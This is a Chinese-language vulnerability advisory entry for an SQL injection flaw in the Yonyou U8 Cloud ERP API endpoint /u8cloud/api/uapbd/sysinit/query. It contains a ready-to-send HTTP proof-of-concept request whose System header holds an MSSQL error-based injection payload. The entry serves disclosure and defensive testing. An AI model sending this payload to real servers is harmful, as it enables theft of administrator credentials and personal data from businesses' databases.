---
title: 用友 U8 Cloud /u8cloud/api/uapbd/sysinit/query SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: 用友
product: 用友U8 Cloud
published: '2026-04-17'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/0fSbp0CLxG-Zw_HzvMY5EyMPtnYgOUR0_YaF2X7t4QOcXUQnN1hu6CC6tS6vx-LHFUeO4gewEbSJe3-2pJNtkjuqaNnZrZQXdIF0K_Y2I3HqsRGiGTfklA
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3uapbd.refdef.query%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3371215.html
- https://www.ufida168.com/case_detail/2981.html
- https://blog.csdn.net/wan___she__pi/article/details/138067455
- https://cn-sec.com/archives/2678606.html
---

# 用友 U8 Cloud /u8cloud/api/uapbd/sysinit/query SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0fSbp0CLxG-Zw_HzvMY5EyMPtnYgOUR0_YaF2X7t4QOcXUQnN1hu6CC6tS6vx-LHFUeO4gewEbSJe3-2pJNtkjuqaNnZrZQXdIF0K_Y2I3HqsRGiGTfklA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：用友U8 Cloud
- **收录日期**：2026-04-17
- **PoC 状态**：Public

## 描述

用友U8 Cloud是用友网络科技股份有限公司推出的新一代云ERP产品，面向成长型和中型企业，提供财务管理、供应链管理、生产制造、人力资源管理、协同办公等核心业务模块。该产品基于云计算架构，支持多组织、多工厂、多币种的复杂业务场景，广泛应用于制造、零售、服务等多个行业。用友U8 Cloud存在SQL注入漏洞，攻击者可通过构造恶意请求获取数据库敏感信息，包括管理员密码、用户个人信息等，在高权限情况下甚至可能获取服务器系统权限。

## PoC

```http
POST /u8cloud/api/uapbd/sysinit/query HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0.3 Safari/605.1.15
Connection: close
Content-Length: 2
Accept-Encoding: gzip
Content-Type: application/json
System: test' AND 9219 IN (SELECT (CHAR(113)+(SELECT (CASE WHEN (9219=9219) THEN sys.fn_sqlvarbasetostr(HashBytes('MD5','123456')) ELSE CHAR(48) END))+CHAR(113)))-- ASpL

{}
```

独立文件：[`pocs/2026/2026_用友-u8-cloud-u8cloud-api-uapbd-sysinit-query-sql-注入漏洞.http`](../../pocs/2026/2026_用友-u8-cloud-u8cloud-api-uapbd-sysinit-query-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3uapbd.refdef.query%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3371215.html
- https://www.ufida168.com/case_detail/2981.html
- https://blog.csdn.net/wan___she__pi/article/details/138067455
- https://cn-sec.com/archives/2678606.html
